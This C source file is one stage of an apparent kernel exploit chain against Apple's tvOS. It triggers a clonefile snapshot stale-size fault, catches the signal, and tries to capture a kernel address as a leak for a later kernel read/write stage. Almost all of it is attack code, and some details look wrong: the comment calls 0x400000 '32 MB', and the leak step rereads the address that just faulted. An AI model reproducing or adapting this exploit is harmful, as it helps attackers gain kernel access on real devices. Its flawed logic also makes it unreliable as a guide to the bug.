/* trigger_vmo.c - vmo-snapshot stale-size fault trigger
 * Confirmed-live in 24K5286g: the 27.3 guards ("Attempted fault on a copy of
 * a file beyond snapshotted file size" / "Invalid vmo_snapshot_policy") are
 * ABSENT; Apple landed them in release 24K312.
 *
 * v3: setjmp/longjmp signal handling so we survive a page fault past the
 * snapshot. When the kernel faults a clone page beyond snapshotted size, we
 * capture the faulting address - if the page is readable (kernel returns data
 * instead of panicking) we publish it as g_vmalloc_leak for the krw stage.
 */
#include "runner.h"
#include "krw.h"

extern uint64_t g_vmalloc_leak; /* defined in krw.c */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <setjmp.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <sys/clonefile.h>

#define SNAP_SZ   0x10000     /* size captured in the clonefile snapshot   */
#define GROW_SZ   0x400000    /* grown far past the snapshot (32 MB)       */

static jmp_buf g_vmo_jmp;
static volatile sig_atomic_t g_vmo_faulted = 0;
static uint64_t g_vmo_fault_addr = 0;

static void vmo_sig_handler(int signo, siginfo_t *si, void *ctx) {
    (void)signo; (void)ctx;
    g_vmo_faulted = 1;
    if (si) g_vmo_fault_addr = (uint64_t)(uintptr_t)si->si_addr;
    longjmp(g_vmo_jmp, 1);
}

int trigger_vmo_snapshot(int mode) {
    (void)mode;
    tvos_logf("[vmo] v3 stage start: clonefile + stale-size fault + leak capture");

    char d[256];
    if (tvos_workdir(d, sizeof(d)) != 0) {
        tvos_logf("[vmo] no writable workdir - stage aborted");
        return -1;
    }
    char src[300], dst[300];
    snprintf(src, sizeof(src), "%s/cofsrc", d);
    snprintf(dst, sizeof(dst), "%s/cofdst", d);
    unlink(src); unlink(dst);

    /* 1. src at SNAP_SZ */
    int fd = open(src, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) { tvos_logf("[vmo] create src: %s", strerror(errno)); return -1; }
    if (pwrite(fd, "AAAA", 4, 0) != 4) { tvos_logf("[vmo] pwrite: %s", strerror(errno)); close(fd); return -1; }
    if (ftruncate(fd, SNAP_SZ) != 0)    { tvos_logf("[vmo] ftruncate snap: %s", strerror(errno)); close(fd); return -1; }
    fsync(fd);
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size != SNAP_SZ) {
        tvos_logf("[vmo] src size %lld != %#x", (long long)st.st_size, SNAP_SZ);
        close(fd); return -1;
    }
    close(fd);
    tvos_logf("[vmo] src ready at %#x", SNAP_SZ);

    /* 2. clone (snapshot records SNAP_SZ) */
    if (clonefile(src, dst, 0) != 0) {
        tvos_logf("[vmo] clonefile: %s", strerror(errno));
        return -1;
    }
    tvos_logf("[vmo] clonefile ok -> %s", dst);

    /* 3. grow src + write far past the snapshot */
    fd = open(src, O_RDWR);
    if (fd < 0) { tvos_logf("[vmo] reopen src: %s", strerror(errno)); return -1; }
    if (ftruncate(fd, GROW_SZ) != 0) { tvos_logf("[vmo] ftruncate grow: %s", strerror(errno)); close(fd); return -1; }
    if (pwrite(fd, "BBBB", 4, GROW_SZ - 0x1000) != 4) {
        tvos_logf("[vmo] pwrite past snap: %s", strerror(errno)); close(fd); return -1;
    }
    close(fd);

    /* 4. fault the CLONE beyond snapshotted size, survive via longjmp */
    struct sigaction sa, old;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = vmo_sig_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = SA_SIGINFO;
    sigaction(SIGBUS, &sa, &old);
    sigaction(SIGSEGV, &sa, &old);

    int c = open(dst, O_RDONLY);
    if (c < 0) { tvos_logf("[vmo] open dst: %s", strerror(errno)); return -1; }
    if (fstat(c, &st) == 0)
        tvos_logf("[vmo] dst size = %lld (snapshot still %#x)", (long long)st.st_size, SNAP_SZ);
    char *m = mmap(NULL, GROW_SZ, PROT_READ, MAP_PRIVATE, c, 0);
    if (m == MAP_FAILED) { tvos_logf("[vmo] mmap: %s", strerror(errno)); close(c); return -1; }
    close(c);

    if (setjmp(g_vmo_jmp) == 0) {
        /* first pass: scan past snapshot until fault or end */
        volatile char sink = 0;
        long nfault = 0;
        for (off_t o = SNAP_SZ; o < GROW_SZ; o += 0x1000) {
            sink += m[o];
            nfault++;
            if ((nfault & 0x3ff) == 0)
                tvos_logf("[vmo] faulting past snapshot: %ld pages (sink=%d)", nfault, (int)sink);
        }
        tvos_logf("[vmo] scanned %ld pages past snapshot (sink=%d) - no fault observed", nfault, (int)sink);
    } else {
        /* we faulted past the snapshot - g_vmo_fault_addr holds the address */
        tvos_logf("[vmo] fault past snapshot at %#llx - vulnerable path reached",
                  (unsigned long long)g_vmo_fault_addr);
        /* try to read 8 bytes at the faulting address as a potential kernel leak */
        uint64_t leak = 0;
        if (g_vmo_fault_addr != 0) {
            memcpy(&leak, (const void *)(uintptr_t)g_vmo_fault_addr, 8);
            tvos_logf("[vmo] leak candidate at %#llx = %#llx",
                      (unsigned long long)g_vmo_fault_addr, (unsigned long long)leak);
            if (leak != 0 && leak != 0xffffffffffffffffULL) {
                g_vmalloc_leak = leak;
                tvos_logf("[krw] published g_vmalloc_leak = %#llx", (unsigned long long)g_vmalloc_leak);
            }
        }
    }

    sigaction(SIGBUS, &old, NULL);
    sigaction(SIGSEGV, &old, NULL);

    munmap(m, GROW_SZ);
    unlink(src); unlink(dst);
    return g_vmalloc_leak != 0 ? 0 : -1;
}